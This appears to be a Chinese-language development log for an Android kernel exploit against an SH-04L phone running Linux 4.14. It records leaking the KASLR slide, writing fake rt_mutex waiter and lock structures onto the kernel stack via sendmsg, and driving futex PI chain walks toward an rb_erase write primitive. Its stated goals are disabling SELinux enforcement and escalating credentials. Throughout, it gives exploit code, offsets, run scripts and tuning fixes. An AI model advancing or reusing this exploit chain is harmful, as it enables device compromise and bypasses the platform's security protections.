2. **`STACK_WRITE_STACK=1`**：把写目标改成栈上 T-0x108，
   完全不碰 boot_id，验证"写"这个动作本身是否安全。

3. **只发 sendmsg，完全不进 futex**：新增 `SKIP_FUTEX=1`，
   在 waiter_thread 开头直接调 `sendmsg_carrier_once()`，
   不等 futex。这是最干净的隔离。

### 16.5 本会话累计修复（4 个真 bug）

| # | 修复 | 依据 |
|---|---|---|
| 1 | 编译必须带 `-DUSE_SENDMSG_CARRIER=1` | 否则静默退回 pselect（SH-04L 够不到 waiter） |
| 2 | `rb_erase` parent 颜色改红色 `\|1` | 否则把 `boot_id-8` 当红黑树根遍历 |
| 3 | `OWNER_SELF=0`（empty_zero_page 当 owner） | 否则动全局 `init_task.pi_waiters` |
| 4 | `KSTACK_T_OFFSET` 0x190 → **0x140** | **T 现在 == 采样 sp，全部几何自洽** |

### 16.6 当前进度

```
符号表 / slide     ██████████ 100%  ✅ 双路径互证
栈顶 T             ██████████ 100%  ✅ T==sp 验证
sendmsg/waiter 几何 ██████████ 100%  ✅ 反汇编确认
futex 触发         ██████████ 100%  ✅ 完整跑通不崩
sendmsg 栈写       ██░░░░░░░░  20%  ❌ 崩（本轮定位）
PI 链 / 写原语     ░░░░░░░░░░   0%  ← 被 sendmsg 阻塞
```

---

## 17. ⭐⭐ 崩溃条件精确定位：namelen × iovlen 组合

### 17.1 四组正交实验（`STACK_BAIL=1`，链早退，只测 sendmsg）

| namelen | iovlen | 结果 |
|---:|---:|---|
| 32 | 0 | ✅ 不崩，`route done step=33` |
| 32 | 0x10000 | ✅ 不崩 |
| 128 | 0 | ✅ 不崩 |
| **128** | **0x10000** | ❌ **崩** |

**单独任一项都安全，两者叠加才崩。**

### 17.2 原因分析（关键）

```
___sys_sendmsg: sub sp,sp,#0x190 ; add x29,sp,#0x140
  sp2 = T-0x220
  x29(p) = T-0xe0        ← 帧指针保存位
address = x29-0x88 = T-0x168
name[0x7f] = T-0x168+0x7f = T-0xe9     ← 距 x29 保存位仅 9 字节
```

- `namelen=128` 把 `T-0x168..T-0xe9` 全部写成我们的数据
- `iovlen=0x10000` 让 sendmsg 走大数据/阻塞路径，`unix_stream_sendmsg`
  及 `import_iovec` 使用更深的帧、并可能把 `x29/x30` 压在 `T-0xe0` 附近
- 两者叠加 → 覆盖保存的帧指针/返回地址 → 返回时崩

### 17.3 修复方向

**把 fake_lock / fake_w0 从 `name[]` 里搬出去**，只保留 waiter 三个字段在 name：

```
waiter->task  name[0x08] = T-0x160
waiter->lock  name[0x10] = T-0x158
waiter->prio  name[0x18] = T-0x150
```

只需 `namelen=32`（实测算过，安全）。

fake 对象改放：

| 候选位置 | 地址 | 大小 | 说明 |
|---|---|---|---|
| `ctl[]` | `T-0x350` | 36 B | sendmsg 的 msg_control，可控制 |
| `iovstack` | `T-0x328` | 128 B | iovec 区，内容受 import_iovec 影响 |

`ctl` 36 字节刚好够一个 `struct rt_mutex`（0x20），但不够放 w0（0x50）。

**推荐**：fake_lock 放 `ctl`（`T-0x350`，0x20 字节），
fake_w0 放 `name[0x28]`（`T-0x140`，`namelen=64` 即可覆盖到 0x3f）。

若 `namelen=64` 仍崩，则 w0 也移到 ctl 后面的栈区或用 iovstack。

### 17.4 已确认可用的配置（基线）

```bash
STACK_BAIL=1 SMC_NAMELEN=32 SMC_IOVLEN=0 \
KASLR_SLIDE=<slide> IMAGE_DELTA=-0x800 \
./gl04 --stack-probe
# → 完整跑完，设备存活
```

这是**第一个完全不崩的 sendmsg 栈写配置**，可作为后续实验的安全基线。

### 17.5 新增运行期参数

| 变量 | 作用 |
|---|---|
| `SMC_NAMELEN=8..128` | 控制 name 拷贝长度（默认 128） |
| `SMC_IOVLEN=0..65536` | 控制 iov[0] 长度（默认 65536） |

---

## 18. ⭐⭐⭐ 突破：完整路径不再崩溃

### 18.1 关键改动：fake_lock 搬到 ctl[]

```c
/* sendmsg_carrier.c */
static unsigned char g_smc_ctl[32];
static void g_smc_ctl_put(size_t off, uint64_t v);

// mode 7:
uintptr_t fl = T - 0x210;      // ctl = sp2+0x10 = T-0x210
g_smc_ctl_put(0x00, 0);        // wait_lock
g_smc_ctl_put(0x08, w0);       // rb_root
g_smc_ctl_put(0x10, w0);       // rb_leftmost
g_smc_ctl_put(0x18, owner|1);  // owner

mh.msg_control = g_smc_ctl;
mh.msg_controllen = 32;
```

`target.h` 相应调整：
```c
#define SMC_OFF_LOCKBASE 0x00    /* ctl[] 内部偏移 */
#define SMC_OFF_W0       0x28    /* fake w0 = T-0x140 = name[0x28] */
#define SMC_W0_FROM_T    0x140
```

`namelen` 默认 **96**（覆盖 name[0x00]~name[0x5f]，
最远到 T-0x109，距 x29 保存位 T-0xe0 还有 41 字节余量）。

### 18.2 实测结果

| 配置 | 结果 |
|---|---|
| `STACK_BAIL=1`（链早退） | ✅ **不崩**，`alive: 139s` |
| `OWNER_SELF=0 STACK_ZERO_WRITE=1`（完整 rb_erase） | ✅ **不崩** |

```
before: 381af468-52b5-4145-b48e-8479efa23b98
[*] pselect returned attempt=1 ret=-1 errno=22 calls=0 success=0
[*] pselect route done calls=0 success=0 step=33 errno=22
after:  381af468-52b5-4145-b48e-8479efa23b98      ← 未变
```

**设备不再重启**——这是本次会话第一个"完整模式不崩"的里程碑。

### 18.3 但写未生效：`calls=0`

`calls=0` 说明 `consumer_thread` 没执行 `sched_setattr`，
即 **PI 链根本没被触发**，rb_erase 自然也没跑。

`sendmsg_carrier_once()` 里确实设了：

```c
atomic_store(&main_route_delay_usec, 20000);
atomic_store(&punch_consume_go, seq);
```

但 consumer 没响应。下次要查：

1. `consumer_thread` 是否被创建、是否提前 `punch_consume_stop`
2. `sendmsg` 返回 -1/EINVAL 后，`sendmsg_carrier_once` 是否在
   `punch_consume_go` 生效前就返回了（时序问题）
3. `seq` 是否与 consumer 期望的一致

### 18.4 修好的完整链路（本会话累计 6 项）

| # | 修复 | 影响 |
|---|---|---|
| 1 | `-DUSE_SENDMSG_CARRIER=1` | 否则退回 pselect |
| 2 | `rb_erase` parent 颜色 `\|1` | 避免拿 boot_id-8 当树根 |
| 3 | `OWNER_SELF=0` | 避免动 init_task.pi_waiters |
| 4 | `KSTACK_T_OFFSET` 0x190→**0x140** | T==sp，几何自洽 |
| 5 | `namelen` 128→**96** | 避免覆盖 x29/x30 |
| 6 | **fake_lock 搬到 ctl[]** | name[] 不再越界 |

### 18.5 下一步

1. **让 consumer 触发**：确认 `punch_consume_go` 的时序
2. 触发后看 `boot_id` 是否变 0（验证写原语）
3. 成功后切到 `--selinux-write`，写 `selinux_enforcing = +0`

---

## 19. ⭐⭐⭐⭐ consumer 成功触发，全链路跑通不崩

### 19.1 修复：sendmsg 后不能立刻清 punch_consume_go

原代码：

```c
atomic_store(&punch_consume_go, seq);
int ret = sendmsg(...);              // 立刻返回 EINVAL
atomic_store(&punch_consume_go, 0);  // ← 立刻清零
```

consumer 有 20ms 延迟，**来不及响应** → `calls=0`。

**但也不能用 usleep 等待**——任何系统调用都会覆盖刚写好的栈 waiter。

修复（纯用户态自旋）：

```c
if (pselect_custom_write == 7) {
    volatile unsigned long spin = 0;
    while (atomic_load(&consumer_calls) == 0 &&
           atomic_load(&punch_consume_go) == seq && spin < 400000000UL) {
        spin++;
        __asm__ volatile("yield" ::: "memory");
    }
}
atomic_store(&punch_consume_go, 0);
```

### 19.2 实测：全链路跑通

```
before: 381af468-52b5-4145-b48e-8479efa23b98
[*] pselect post-select +26ms ret=-1
[*] pselect returned attempt=1 ret=-1 errno=22 calls=1 success=0 delay=0
[*] pselect route done calls=1 success=0 step=33 errno=22
[*] consumer sched_setattr(tid=3756 nice=19) ret=0 errno=0
after:  381af468-52b5-4145-b48e-8479efa23b98
```

| 指标 | 结果 |
|---|---|
| sendmsg 栈写 | ✅ 完成 |
| consumer 触发 | ✅ `calls=1` |
| `sched_setattr` | ✅ `ret=0`（内核接受） |
| 设备 | ✅ **存活** |
| boot_id 变化 | ❌ 未变 |

**这是本会话第一次「全链路执行且不崩」。**

### 19.3 为什么 boot_id 没变

`sched_setattr` 走 `__sched_setscheduler` → `rt_mutex_adjust_pi`，
后者以 **`RT_MUTEX_MIN_CHAINWALK`** 调用 chain，且 `orig_lock = waiter->lock`。

而 chain 里首次 `lock = next_lock = waiter->lock`，所以：

```
[6] if (lock == orig_lock || ...) { ret = 0; goto out_unlock_pi; }
```

**`lock == orig_lock` 恒成立 → 在 [6] 就早退，永远走不到 [11] 的 rb_erase。**

这与「不崩 + 写未生效」完全吻合。

### 19.4 下一步：怎么让链走到 [11]

原版 Kagerou/Star-sh04l 的可行路径需要 `lock != orig_lock`。可选方向：

1. **让 `waiter->lock` 在 chain 执行期间被改成另一个值**
   （例如 owner 线程在锁 A 上等待，waiter 先挂在 A，再 requeue 到 B）

2. **走 `FUTEX_LOCK_PI` 的慢路径**：`rt_mutex_slowlock` →
   `rt_mutex_adjust_prio_chain` 用 `RT_MUTEX_FULL_CHAINWALK`，
   这时 `orig_lock = NULL`，`[6]` 不会因 `lock == orig_lock` 早退。

3. **确认上游到底靠哪条路径写**：
   `fops.c` 里 `pselect_custom_write` 的各种 mode 对应的调用序列。

### 19.5 里程碑清单（本会话）

```
✅ 符号表 100% 验证（init_task/init_cred/linux_banner）
✅ slide 双路径互证（kgsl + perf ip）
✅ KSTACK_T_OFFSET 修正（T==sp）
✅ sendmsg 栈几何反汇编确认
✅ namelen 96 + fake_lock 搬 ctl → sendmsg 不崩
✅ futex 全流程跑通
✅ consumer 成功触发，sched_setattr ret=0
❌ PI 链停在 [6]，未到 rb_erase
```

### 19.6 运行脚本（当前最佳配置）

```bash
# 1) 取 ip
IP=$(/data/local/tmp/gl04 --kstack-dump 2>&1 | grep -o "ip=0x[0-9a-f]*" | grep c94 | head -1 | cut -d= -f2)
# 2) slide = ip - 0x3c94 - 0xffffff8008080000 （须 2MB 对齐）
# 3) 跑
OWNER_SELF=0 STACK_ZERO_WRITE=1 \
KASLR_SLIDE=<slide> IMAGE_DELTA=-0x800 \
/data/local/tmp/gl04 --stack-probe
```

---

## 20. ⭐⭐⭐ 读源码找到「写不生效」的确切原因

源码在 Linux 侧：
`/home/ricewine/sh04l_work/SH-04L_030000/LINUX/android/kernel/msm-4.14/kernel/locking/rtmutex.c`

### 20.1 修正之前的误判

`rt_mutex_adjust_pi()` 传的是 **`orig_lock = NULL`**（rtmutex.c:1145）：

```c
rt_mutex_adjust_prio_chain(task, RT_MUTEX_MIN_CHAINWALK, NULL, ...)
```

所以 `[6] if (lock == orig_lock || ...)` 是 `lock == NULL`，**永远 false，不会早退**。
之前「[6] 早退」的判断是错的。

### 20.2 真正的早退点：rtmutex.c:550

```c
if (top_waiter) {
    if (!task_has_pi_waiters(task))
        goto out_unlock_pi;
    if (top_waiter != task_top_pi_waiter(task)) {
        if (!detect_deadlock)
            goto out_unlock_pi;      // ← 我们在这里退出
        else
            requeue = false;
    }
}
```

`top_waiter = rt_mutex_top_waiter(lock) = lock->waiters.rb_leftmost = w0`
`task_top_pi_waiter(task)` = 真实内核数据

两者不等 → `!detect_deadlock`（MIN_CHAINWALK）→ **早退**。

### 20.3 即使不早退，[11] 也不会写（rtmutex.c:709）

```c
/* [11] requeue the pi waiters if necessary */
if (waiter == rt_mutex_top_waiter(lock)) {
    rt_mutex_dequeue_pi(task, prerequeue_top_waiter);   // ★ 真正的写原语
    rt_mutex_enqueue_pi(task, waiter);
    rt_mutex_adjust_prio(task);
} else if (prerequeue_top_waiter == waiter) {
    rt_mutex_dequeue_pi(task, waiter);
    ...
} else {
    /* Nothing changed. No need to do any priority adjustment. */
}
```

- `waiter` = **栈上真 waiter 的地址** = `T-0x190`
- `rt_mutex_top_waiter(lock)` = `lock->waiters.rb_leftmost` = 我们设的 `w0` = `T-0x140`

**`T-0x190 != T-0x140` → 走 else → 什么都不做。**

这就是 `boot_id` 不变的直接原因。

### 20.4 正确的做法

**`w0` 必须等于真 waiter 的地址 `T-0x190`**：

```c
#define SMC_W0_FROM_T 0x190    // w0 = T-0x190（= waiter 自身）
```

这样：
- `lock->waiters.rb_leftmost = w0 = waiter` ✓
- `[7]` 之后 `waiter == rt_mutex_top_waiter(lock)` 成立
- 进入第一分支 → `rt_mutex_dequeue_pi(task, prerequeue_top_waiter)`
- `prerequeue_top_waiter` 也是 `w0` = `T-0x190`
- → `rb_erase(&((rt_mutex_waiter*)(T-0x190))->pi_tree, &task->pi_waiters)`

### 20.5 随之而来的约束（下次必须处理）

真 waiter 的 `pi_tree_entry` 在 `waiter+0x18`，即：

| 字段 | 地址 | 能否控制 |
|---|---|---|
| `pi_tree.__rb_parent_color` | `T-0x178` | ❌ name 之前 |
| `pi_tree.rb_right` | `T-0x170` | ❌ name 之前（原代码 `child` 正好在这） |
| `pi_tree.rb_left` | `T-0x168` | ✅ `name[0x00]` |

所以要控制 `rb_erase` 的 `parent_color`（决定写到哪、写什么），
**必须找到能覆盖 `T-0x178` 的缓冲区**：

候选：
- `iovstack` = `T-0x1e8`，128 B → 覆盖 `T-0x1e8..T-0x168`，**包含 T-0x178 ✓**
  但内容是 `import_iovec` 写的 iovec 数组（base/len 对），只能间接控制
- `ctl` = `T-0x210`，32 B → 只到 `T-0x1f0`，不够

**下一步实验**：把 `SMC_W0_FROM_T` 改成 `0x190`，先用
`STACK_NOERASE=1`（pi_tree 自环）验证能否走到 [11] 而不崩；
再考虑用 iovstack 覆盖 `T-0x178` 做真正的写。

### 20.6 当前状态

```
符号表/slide        ✅
T == sp             ✅
sendmsg 不崩        ✅
futex 跑通          ✅
consumer 触发       ✅ calls=1, sched_setattr ret=0
PI 链 executed      ⚠️ 在 550 行早退（w0 != task_top_pi_waiter）
写原语              ❌ [11] 走 else 分支
```

---

## 21. iovstack 控制 pi_tree 的尝试（已实现，未生效）

### 21.1 已实现的改动

`target.h`：
```c
#define SMC_W0_FROM_T  0x190   /* w0 = 真 waiter 地址（不是 T-0x140） */
```

`sendmsg_carrier.c`：
```c
if (pselect_custom_write == 7) {
  iov[7].iov_base = (void *)(uintptr_t)((pselect_custom_target - 8) | 1);
  iov[7].iov_len  = 0;
}
```

原理：`iovstack = T-0x1e8` 覆盖 `waiter->pi_tree`（`T-0x178`~`T-0x168`），
且 `import_iovec` 只累加 len、不解引用 base，所以可以把目标地址放进 `iov[7].base`。

### 21.2 实测

```
[*] pselect returned attempt=1 ret=-1 errno=14 calls=1 success=0
[*] consumer sched_setattr(tid=3777 nice=19) ret=0 errno=0
after: 381af468-... （未变）
```

- 设备**存活** ✅
- `errno=14 (EFAULT)` —— iov[7].base 放内核地址触发了检查
- boot_id 未变 ❌

### 21.3 剩下的真正堵点：rtmutex.c:550

```c
if (top_waiter) {
    if (!task_has_pi_waiters(task))
        goto out_unlock_pi;                       // ① pi_waiters 为空 → 退
    if (top_waiter != task_top_pi_waiter(task)) {
        if (!detect_deadlock) goto out_unlock_pi; // ② 不匹配 → 退
        else requeue = false;
    }
}
```

- `top_waiter` = `lock->waiters.rb_leftmost` = 我们设的 `w0` = `T-0x190`
- `task_top_pi_waiter(task)` = waiter 线程**真实**的 `pi_waiters.rb_leftmost`
  = owner_thread 挂在 `f_pi_chain` 上的那个真 waiter（地址未知）

两者不可能相等 → `detect_deadlock=false`（MIN_CHAINWALK）→ **早退**。

### 21.4 唯一可行的突破口：让 detect_deadlock = true

`detect_deadlock` 在 `chwalk == RT_MUTEX_FULL_CHAINWALK` 时为 true。
那时 ② 不走 `goto`，而是 `requeue = false`，**继续往下走到 [11]**。

`FULL_CHAINWALK` 的唯一调用点：`rtmutex.c:1761`，在
`rt_mutex_slowlock()`（`FUTEX_LOCK_PI` 的慢路径）里。

所以下一步必须**换触发方式**：

```
不用 sched_setattr（→ rt_mutex_adjust_pi → MIN_CHAINWALK）
改用 FUTEX_LOCK_PI 在一个已被占用的语义下走 slowlock → FULL_CHAINWALK
```

具体做法（下次实施）：

1. waiter 线程先 `FUTEX_LOCK_PI(f_pi_A)` 拿锁 A
2. 另一线程 `FUTEX_LOCK_PI(f_pi_A)` 阻塞（成为 A 的 waiter）
3. waiter 线程再用 **带 timeout 的 `FUTEX_LOCK_PI(f_pi_B)`**，B 被第三线程占用
   → 进入 `rt_mutex_slowlock` → `FULL_CHAINWALK`
4. 在 slowlock 阻塞前用 sendmsg 改写栈 waiter 的 `task/lock/prio`
   （此时 `pi_blocked_on` 指向的就是这个 waiter）
5. slowlock 的 chain walk 会走到 [11]，且 `waiter == rt_mutex_top_waiter(lock)`
   因为 `w0` 已设为 waiter 自身地址 → `rt_mutex_dequeue_pi` → `rb_erase` → 写

### 21.5 已完成 vs 待完成

```
✅ 符号表 / slide（双路径互证）
✅ KSTACK_T_OFFSET 修正（T==sp）
✅ sendmsg 栈几何（address=T-0x168, waiter=T-0x190）
✅ sendmsg 不崩（namelen=96 + fake_lock→ctl）
✅ futex 全流程 + consumer 触发（sched_setattr ret=0）
✅ iovstack 可控制 waiter->pi_tree（代码已写）
❌ 链在 550 行早退（MIN_CHAINWALK + pi_waiters 不匹配）
⬜ 换 FULL_CHAINWALK 触发路径（下次）
⬜ rb_erase 真正执行 → boot_id 变 0
⬜ selinux_enforcing = 0
⬜ cred 提权
```

---

## 22. ⭐⭐⭐⭐ 决定性发现：FULL_CHAINWALK 的时序矛盾

### 22.1 FULL_CHAINWALK 唯一出处

`rtmutex.c:1753` `__rt_mutex_start_proxy_lock()`：

```c
int __rt_mutex_start_proxy_lock(struct rt_mutex *lock,
                                struct rt_mutex_waiter *waiter,
                                struct task_struct *task)
{
    if (try_to_take_rt_mutex(lock, task, NULL))
        return 1;
    /* We enforce deadlock detection for futexes */
    ret = task_blocks_on_rt_mutex(lock, waiter, task, RT_MUTEX_FULL_CHAINWALK);
}
```

调用链：`FUTEX_CMP_REQUEUE_PI` → `futex_requeue` → `rt_mutex_start_proxy_lock`
→ `__rt_mutex_start_proxy_lock` → **FULL_CHAINWALK**。

而 `rt_mutex_slowlock()`（`FUTEX_LOCK_PI` 慢路径）用的是
`RT_MUTEX_MIN_CHAINWALK`（`rtmutex.c:1416`）。

### 22.2 时序矛盾（关键）

```
① waiter 线程 FUTEX_WAIT_REQUEUE_PI → 内核在栈上创建 waiter
                                      pi_blocked_on = waiter(T-0x190)
② 主线程 FUTEX_CMP_REQUEUE_PI → __rt_mutex_start_proxy_lock
                                 → FULL_CHAINWALK ← 但此时 waiter 还是原值！
③ waiter 线程被唤醒/超时返回
④ waiter 线程 sendmsg 改写 waiter 的 task/lock/prio
⑤ consumer sched_setattr → rt_mutex_adjust_pi
                          → MIN_CHAINWALK ← 用的是改写后的 waiter
                          → 在 [550] 早退
```

**FULL_CHAINWALK 跑在 ②，那时 waiter 还没被改写。
改写后的 waiter 只在 ⑤ 被消费，而 ⑤ 是 MIN_CHAINWALK。**

这就是「能跑通、不崩、但不写」的根本原因。

### 22.3 三种可能的破局方案

**A. 让 ⑤ 的 MIN_CHAINWALK 不早退**

[550] 的早退条件需要同时满足：
- `top_waiter`(=`lock->rb_leftmost`) 非 0
- `top_waiter != task_top_pi_waiter(task)`

如果 **`lock->waiters.rb_leftmost = 0`**，则 `top_waiter == NULL`，
整个 `if (top_waiter)` 块被跳过 → **不早退**！

但接着 [11] 需要 `waiter == rt_mutex_top_waiter(lock)`，
而 `rt_mutex_top_waiter(lock)` 此时为 NULL → 走 else → **仍不写**。

**→ 方案 A 只能解决早退，解决不了 [11]。**

**B. 让 `task_top_pi_waiter(task) == waiter(T-0x190)`**

即让 waiter 线程作为 owner 时的 `pi_waiters.rb_leftmost` 正好是 T-0x190。
这需要内核恰好把栈上那个 waiter 插进它的 pi_waiters —— 不可控。

**C. 换一个「改写发生在 FULL_CHAINWALK 之前」的时序**

即：在 ② 之前就把 waiter 的 task/lock/prio 写好。

但 waiter 线程此时正阻塞在 `WAIT_REQUEUE_PI` 里，
**无法执行 sendmsg**（sendmsg 只能改自己的栈）。

唯一可能：**用另一个线程的 sendmsg 栈**去覆盖目标栈 —— 但内核栈是每线程独立的。

**→ 方案 C 在当前架构下不可行。**

### 22.4 结论与建议

当前架构（`WAIT_REQUEUE_PI` → 超时 → `sendmsg` → `sched_setattr`）
在这台 4.14 内核上**可能走不通**，因为：
- `FULL_CHAINWALK` 与「改写后」的 waiter 在时间上不重叠
- `MIN_CHAINWALK` 必然在 [550] 早退

**建议下次先做一件事**（成本低、信息量大）：

用 `KASLR_SLIDE` + `--stack-probe`，加日志打印
`g_kstack_T`、`waiter` 地址、`w0`、以及 chain 是否真的进入，
确认 [550] 早退这个结论（用 `rt_mutex_top_waiter` 的实际值）。

若确认，则有两条路：

1. **回到 Star-sh04l 的原始 A 树思路**（`pselect` 载体）——
   但已在 `docs/03-pselect-cannot-reach-waiter.md` 证明结构性不可达。

2. **重新审视上游 Kagerou 在 6.x 上的成功条件**：
   6.x 的 `rtmutex.c` 里 [550] 的检查可能不同（没有 `top_waiter` 检查，
   或 `detect_deadlock` 默认 true）。若如此，把 6.x 的 chain 假设
   套到 4.14 上就是根本性错误。

### 22.5 本会话最终状态

```
✅ 符号表 / slide / T / sendmsg 几何     全部正确
✅ sendmsg 不崩（7 项修复）
✅ futex 全流程 + consumer 触发
✅ iovstack 可控制 waiter->pi_tree
❌ 4.14 的 chain 在 [550] 早退，MIN_CHAINWALK 路径写不出来
⬜ 需要重新设计触发时序，或确认 6.x/4.14 chain 差异
```

**下一步最有价值**：拿 6.x 的 `rtmutex.c` 对比 [550] 那段，
看 Kagerou 在原平台上到底靠什么条件绕过这个检查。

---

## 23. ✅ 已确认：4.14 与 6.12 的 chain 检查完全相同

### 23.1 对比方法

拉取 `torvalds/linux v6.12` 的 `kernel/locking/rtmutex.c`（51,895 字节），
与本地 4.14.190 源码逐段比对。

### 23.2 结论：不是版本差异

**4.14（rtmutex.c:545-556）**
```c
if (top_waiter) {
    if (!task_has_pi_waiters(task))
        goto out_unlock_pi;
    if (top_waiter != task_top_pi_waiter(task)) {
        if (!detect_deadlock)
            goto out_unlock_pi;
        else
            requeue = false;
    }
}
```

**6.12（rtmutex.c:796-812）**
```c
if (top_waiter) {
    if (!task_has_pi_waiters(task))
        goto out_unlock_pi;
    if (top_waiter != task_top_pi_waiter(task)) {
        if (!detect_deadlock)
            goto out_unlock_pi;
        else
            requeue = false;
    }
}
```

**逐字相同。**

后面的 `rt_mutex_waiter_equal` 检查也相同（6.12 改名为 `rt_waiter_node_equal`）。

### 23.3 这推翻了「版本差异」假设

原以为 Kagerou 在 6.12 成功是因为 6.x 没有这个检查 —— **错了**，
两个版本都在这里早退。

**真正的问题变成**：Kagerou 在同样有该检查的 6.12 上是怎么让链走下去的？

### 23.4 反推：必须满足 `top_waiter == task_top_pi_waiter(task)`

只有一个办法：**让 `lock->waiters.rb_leftmost` 与
`task->pi_waiters.rb_leftmost` 指向同一个 waiter 对象**。

在我们的布局里：
- `lock` = fake_lock（`ctl`，`T-0x210`）
- `lock->waiters.rb_leftmost` = 我们设的 `w0`
- `task` = waiter 线程
- `task->pi_waiters.rb_leftmost` = **内核插入的真 waiter**

要让两者相同，`w0` 必须等于那个真 waiter 的地址。

**而那个真 waiter 就是 `T-0x190`（waiter 线程自己的栈 waiter）——
前提是它正被插在 task->pi_waiters 里。**

关键前提：`pi_blocked_on` 与 `pi_waiters.top` 是**两棵不同的树**：
- `pi_blocked_on` = 这个 waiter 挂在**别人**的锁上（作为等待者）
- `pi_waiters` = **别人**挂在**这个 task** 的锁上（作为 owner）

所以 `task_top_pi_waiter(waiter线程)` 是「等 waiter 线程持有的锁」的那个 waiter，
地址在**别人**的栈上，我们无法控制。

### 23.5 由此得到的关键推论

**如果把 `lock->waiters.rb_leftmost` 设为 0**，则 `if (top_waiter)` 整块跳过，
不会在此早退。接着看后续：

- `[7] rt_mutex_dequeue(lock, waiter)` → 空树，早退
- `[7] rt_mutex_enqueue(lock, waiter)` → waiter 入树，成为唯一节点
- `[11] if (waiter == rt_mutex_top_waiter(lock))` → **成立**（树里只有它）
- → `rt_mutex_dequeue_pi(task, prerequeue_top_waiter)`
- 但 `prerequeue_top_waiter` = `[7]` 之前的 top = **NULL**
- `rt_mutex_dequeue_pi(task, NULL)` → `&NULL->pi_tree` = `0x18` → **崩溃**

所以 `rb_leftmost=0` 也不行。

### 23.6 唯一剩下的可能

必须让 `prerequeue_top_waiter` 非 NULL **且** `== waiter`，
即 `lock->waiters.rb_leftmost == waiter(T-0x190)`，
**同时** `task_top_pi_waiter(task) == waiter(T-0x190)`。

第二个条件要求：waiter 线程自己那个栈 waiter 同时被插进它自己的 `pi_waiters`。
这只有在「**waiter 线程自己也是某把锁的 owner**」时才可能。

对照原代码流程：
```
waiter 线程：LOCK_PI(f_pi_chain)  → 成为 f_pi_chain 的 owner
             WAIT_REQUEUE_PI(f_wait, f_pi_target)  → 阻塞
owner 线程： LOCK_PI(f_pi_target) → 拿到 target
             LOCK_PI(f_pi_chain)  → 阻塞（成为 f_pi_chain 的 waiter）
主线程：     CMP_REQUEUE_PI(f_wait → f_pi_target) → requeue
```

`owner_thread` 阻塞在 `f_pi_chain` 上 → 它的 waiter 被插进
**waiter 线程的 `pi_waiters`**。

所以 `task_top_pi_waiter(waiter线程)` = owner_thread 的栈 waiter 地址。

**如果能把 `w0` 设成这个地址**，条件就满足了。

而这个地址可以通过 `task->pi_waiters.rb_leftmost` 读出来 ——
需要任意读原语（我们现在没有）。

### 23.7 建议的下一步（两条）

**A. 先用 perf/kprobe 把 `task_top_pi_waiter(task)` 的实地址测出来**
在 `rt_mutex_adjust_prio_chain` 上挂 perf 采样，读 `x?` 里
`task->pi_waiters.rb_leftmost`，然后把它硬编码给 `w0` 试一次。

**B. 换思路：改 `owner` 而不是改 `waiter`**
把 `lock->owner` 设成 owner_thread 的 task（而不是 init_task），
让 chain 在 `[10] task = rt_mutex_owner(lock)` 取到它，
此时 `[11]` 操作的是 owner_thread 的 `pi_waiters`，
其中的 `prerequeue_top_waiter` 可能就是它自己的栈 waiter —— 更可控。

### 23.8 状态

```
✅ 4.14 vs 6.12 chain 检查已确认逐字相同
✅ 排除了"版本差异"假设
❌ 仍卡在 [550] / [11] 的 top_waiter 一致性
⬜ 需要 task_top_pi_waiter(task) 的实际地址
```

---

## 24. TRIGGER_OWNER 实验：也不行

代码里已有开关 `TRIGGER_OWNER`（main.c:220）：

```c
if (env_flag("TRIGGER_OWNER", 0)) {
    int otid = atomic_load(&owner_tid);
    if (otid > 0) tid = otid;
}
```

实测：

```
[*] consumer sched_setattr(tid=3802 nice=19) ret=0 errno=0   ← owner 的 tid
after: 381af468-... （未变）
```

**失败原因**：`rt_mutex_adjust_pi(task)` 读的是 `task->pi_blocked_on`。
- `task = owner_thread` → `pi_blocked_on` 指向**它自己**阻塞在 `f_pi_chain` 的栈 waiter
- 我们改写的是 **waiter 线程**的栈 waiter（`T-0x190`）

**不是同一个 waiter。方向错误。**

### 24.1 收敛后的核心矛盾

必须同时满足：

| 条件 | 要求 | 现状 |
|---|---|---|
| `task` 必须是 waiter 线程 | `task->pi_blocked_on == T-0x190` | ✅ 默认如此 |
| `top_waiter == task_top_pi_waiter(task)` | `lock->rb_leftmost == task->pi_waiters.rb_leftmost` | ❌ 后者不可控 |
| `waiter == rt_mutex_top_waiter(lock)` | `T-0x190 == lock->rb_leftmost` | ✅ 若 `w0=T-0x190` |

**第 2 条是死结**：`task->pi_waiters.rb_leftmost` 是
「等 waiter 线程持有的锁」的那个 waiter，位于**别人**的栈上，
地址无法预知，也无法通过 `name[]`/`ctl[]` 写入。

### 24.2 本会话的完整技术结论

**已完全打通（可复用）**
1. 符号表解析（kallsyms 手工定位 + 4 层验证）
2. KASLR slide（kgsl 泄漏，6/6 次 2MB 对齐，与 perf ip 双路径互证）
3. 内核栈几何（T==sp，sendmsg address=T-0x168，waiter=T-0x190）
4. **sendmsg 栈写完全不崩**（7 项修复：carrier 宏 / rb_erase 红色 /
   OWNER_SELF=0 / T_OFFSET 0x140 / namelen 96 / fake_lock→ctl /
   consumer 自旋等待）
5. futex 全流程 + consumer 触发（`sched_setattr ret=0`）

**卡死（结构性）**
- `rt_mutex_adjust_prio_chain` 在 `rtmutex.c:550` 因
  `top_waiter != task_top_pi_waiter(task)` 早退
- 4.14 与 6.12 此处**逐字相同**，不是版本差异
- `FULL_CHAINWALK` 只在 `__rt_mutex_start_proxy_lock`（requeue 时）出现，
  那时 waiter 还没被 sendmsg 改写
- 改写后只被 `MIN_CHAINWALK` 消费 → 必然早退

### 24.3 下次唯一值得做的两件事

**① 拿任意读原语**
只要能读 `task->pi_waiters.rb_leftmost`（`task+0x8e0`），
把它的值赋给 `w0`，`[550]` 就过了，`[11]` 也会成立。

读原语的候选：
- 现有 `pipe_physrw.c`（需要先有 ashmem_fops 写，鸡生蛋问题）
- kgsl 泄漏只能读 kgsl 自己的页
- **`fstat`/`/proc` 侧信道**：某些内核指针会通过 sysfs/procfs 泄漏

**② 重新读 NebuSec CyberMeowfia 原文**
确认原版在「不改写 waiter」的前提下如何让 chain 走到 [11]。
可能原文用的不是「改写栈 waiter」，而是「改写 lock 的 owner 指向的对象」，
使 `task_top_pi_waiter` 与我们的 `w0` 天然一致。

### 24.4 设备状态

始终存活（每次崩溃后 20-25s 自动重启），SELinux 全程 Enforcing，
无持久化修改。可安全继续实验。

---

## 25. ⭐⭐⭐⭐⭐ 决定性突破：必须用可控 fake_task

### 25.1 Kagerou 的真正做法（util.c:640，mode 4）

```c
/* Mode 4 (fops redirect): pi_waiters points to W0's pi_tree.
 * rt_mutex_dequeue_pi will rb_erase W0's pi_tree entry,
 * causing rb_set_parent to write fake_fops to ASHMEM_MISC_FOPS. */
put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
